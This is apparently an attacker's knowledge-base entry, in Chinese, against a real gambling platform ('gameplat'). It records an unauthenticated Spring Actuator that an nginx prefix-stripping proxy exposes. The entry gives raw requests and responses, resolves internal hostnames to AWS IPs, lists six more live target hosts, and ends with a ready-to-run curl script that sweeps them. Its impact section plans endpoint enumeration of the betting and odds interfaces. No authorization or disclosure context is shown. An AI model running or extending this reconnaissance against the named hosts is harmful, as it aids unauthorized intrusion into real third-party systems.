# gameplat / 122体育 —— /api-aty 前缀剥离反代 → 上游体育网关 Actuator 未授权

## 结论
前端 nginx 同时反代两个后端：
- `/api/**`     → 主站 Spring 后端（全局鉴权过滤器，非白名单一律 401 + requestId/x-request-id，基线对照）
- `/api-aty/**` → **独立的公开体育网关**，nginx 把 `api-aty` 前缀剥掉后转发，上游无任何鉴权。

因此主站 `/actuator`、`/api/actuator` 全 404/401（见知识库「CN7/gameplat 管理组件面全否」那条），
但 `/api-aty/actuator` 匿名 200 —— 两个结论并不矛盾，因为根本不是同一个上游。

## 复现（实测原始回显）

### 1. Actuator 根
```
GET /api-aty/actuator HTTP/1.1
Host: <front-host>
User-Agent: Mozilla/5.0
Accept: */*
```
```
HTTP/2 200
{"_links":{
  "self":{"href":"http://aty-aws.abcsport8.com/actuator","templated":false},
  "health":{"href":"http://aty-aws.abcsport8.com/actuator/health","templated":false},
  "health-path":{"href":"http://aty-aws.abcsport8.com/actuator/health/{*path}","templated":true},
  "info":{"href":"http://aty-aws.abcsport8.com/actuator/info","templated":false}
}}
```
→ 内部上游主机名直接写在 `_links` 的绝对 href 里。

### 2. 上游存活
```
GET /api-aty/actuator/health
```
```
HTTP/2 200
{"status":"UP"}
```

### 3. 证明确实是前缀剥离，而不是主站路由（关键对照）
```
GET /api-aty/api/agent/zzz_notexist_6280
```
```
HTTP/2 404
{"timestamp":"2026-11-08T10:19:13.271+00:00",
 "path":"/api/agent/zzz_notexist_6280",
 "status":404,"error":"Not Found","message":null,"requestId":"..."}
```
`path` 里已经没有 `api-aty` → nginx 剥离后转发。
对照组：同一主机 `GET /api/agent/zzz_notexist_6280`（不带前缀）→ 主站统一 401，错误体带 requestId 与 x-request-id，形态完全不同。

### 4. 直连上游，证明体育面整体零鉴权
```
getent hosts aty-aws.abcsport8.com
# → hk-sport-player-gateway-alb-1610306415.ap-east-1.elb.amazonaws.com
# → 18.166.166.90 / 16.162.144.3   （AWS ap-east-1 ALB）
```
```
GET https://aty-aws.abcsport8.com/actuator              → 200（同体，与经前端一致）
GET https://aty-aws.abcsport8.com/api/sport/match/list  → 200，126821~127937B
  {"code":0,"data":[ 227 条赛事，字段含 matchId/home/away/homeScore/vurl ]}
```
即：不需要 /api-aty 也能直连；/api-aty 只是把这条线从其前端侧暴露出来。

### 5. 横向：同批前端逐台复现
usjz1203.1220029.com、qs2345.qs5050.com:51668、134.122.214.234:5177、
134.122.214.235:5099、38.55.209.13:8457、nqi9fjdkc.39qiusu.cc:51255
→ `/api-aty/actuator` 均 200 / 约 343B 同体（同一上游）。

## 影响边界（为什么是 low）
- 只泄露内部上游主机名与 health，`env` / `heapdump` / `mappings` 均 404（未开放）。
- 真正的价值是**资产/拓扑**：拿到「内部服务名 → 公网可直连的 ELB 域名 → A 记录」的完整跳板，
  并确认 gameplat 体系里存在一台完全独立、免鉴权的体育网关。后续打体育面（赛事/赔率/下注接口）
  应直接对这台上游做端点枚举，不要在前端 SPA 和主站 401 上耗时间。

## 复现脚本

```bash
#!/usr/bin/env bash
# 用法: ./gameplat_api_aty_actuator.sh <FRONT_HOST> [more hosts...]
# 例:   ./gameplat_api_aty_actuator.sh usjz1203.1220029.com 134.122.214.234:5177
set -u
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
[ $# -lt 1 ] && { echo "usage: $0 <FRONT_HOST> [more...]"; exit 1; }

for H in "$@"; do
  echo "===== $H ====="
  echo "--- /api-aty/actuator ---"
  curl -sk --noproxy '*' -m 20 -A "$UA" -w '\n[http=%{http_code} size=%{size_download}]\n' \
       "https://$H/api-aty/actuator"
  echo "--- /api-aty/actuator/health ---"
  curl -sk --noproxy '*' -m 20 -A "$UA" -w '\n[http=%{http_code} size=%{size_download}]\n' \
       "https://$H/api-aty/actuator/health"
  R=$RANDOM
  echo "--- /api-aty/api/agent/zzz_notexist_$R (path 应被剥离) ---"
  curl -sk --noproxy '*' -m 20 -A "$UA" -w '\n[http=%{http_code} size=%{size_download}]\n' \
       "https://$H/api-aty/api/agent/zzz_notexist_$R"
  echo "--- 对照 无前缀 /api/agent/zzz_notexist_$R (应 401) ---"
  curl -sk --noproxy '*' -m 20 -A "$UA" -o /dev/null -w '[http=%{http_code} size=%{size_download}]\n' \
       "https://$H/api/agent/zzz_notexist_$R"
  echo
done

# 拿到 _links 里的上游主机名后：
#   getent hosts <internal-upstream>
#   curl -sk --noproxy '*' "https://<internal-upstream>/actuator"
#   curl -sk --noproxy '*' "https://<internal-upstream>/api/sport/match/list" | head -c 400
```